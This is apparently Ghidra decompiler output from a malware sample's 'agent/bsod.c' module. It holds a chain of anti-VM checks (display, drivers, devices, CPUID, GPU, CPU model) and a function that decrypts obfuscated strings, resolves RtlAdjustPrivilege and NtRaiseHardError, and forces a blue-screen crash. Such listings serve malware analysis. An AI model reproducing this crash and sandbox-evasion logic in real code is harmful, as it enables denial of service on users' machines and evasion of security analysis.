/*
 * agent/bsod.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 2   range: 0x1400046d0 - 0x140004710
 *
 * decrypted strings in this module:
 *   0x14000475c  "NtRaiseHardError"
 *   0x1400047a0  "RtlAdjustPrivilege"
 *   0x1400047ce  "ntdll.dll"
 */

/* ---- FUN_1400046d0 @ 0x1400046d0 ---- */
void FUN_1400046d0(void)

{
  Sleep(500);
  antivm_check_display();
  antivm_check_drivers();
  antivm_check_devices();
  antivm_check_cpuid();
  antivm_check_gpu();
  antivm_check_cpu_model();
  return;
}

/* ---- bsod_trigger @ 0x140004710 ---- */
void bsod_trigger(undefined4 param_1,uint param_2)

{
  undefined1 local_71;
  HMODULE local_70;
  undefined8 local_68;
  undefined2 local_60;
  undefined4 local_50;
  uint local_4c;
  undefined8 local_48;
  undefined8 local_40;
  undefined2 local_38;
  undefined1 local_36;
  undefined8 local_28;
  undefined8 local_20;
  undefined1 local_18;
  undefined4 local_14;
  
  local_28 = DAT_1400c801d;
  local_20 = DAT_1400c8025;
  local_18 = DAT_1400c802d;
  strenc_decrypt((longlong)&local_28,0x10,&DAT_1400c80b0);
  local_48 = DAT_1400c800a;
  local_40 = DAT_1400c8012;
  local_38 = DAT_1400c801a;
  local_36 = DAT_1400c801c;
  strenc_decrypt((longlong)&local_48,0x12,&DAT_1400c80a8);
  local_68 = DAT_1400c8000;
  local_60 = DAT_1400c8008;
  strenc_decrypt((longlong)&local_68,9,&DAT_1400c80a0);
  local_4c = param_2;
  local_14 = param_1;
  if ((DAT_1400ab1d8 == (FARPROC)0x0) || (DAT_1400ab1e0 == (FARPROC)0x0)) {
    local_70 = GetModuleHandleA((LPCSTR)&local_68);
    if (local_70 == (HMODULE)0x0) {
      local_70 = LoadLibraryA((LPCSTR)&local_68);
    }
    if (local_70 == (HMODULE)0x0) {
      return;
    }
    DAT_1400ab1d8 = GetProcAddress(local_70,(LPCSTR)&local_48);
    DAT_1400ab1e0 = GetProcAddress(local_70,(LPCSTR)&local_28);
    if (DAT_1400ab1d8 == (FARPROC)0x0) {
      return;
    }
    if (DAT_1400ab1e0 == (FARPROC)0x0) {
      return;
    }
  }
  local_71 = 0;
  (*DAT_1400ab1d8)((ulonglong)local_4c,1,0,&local_71);
  local_50 = 0;
  (*DAT_1400ab1e0)(0xc0000420,0,0,0,6,&local_50);
  return;
}

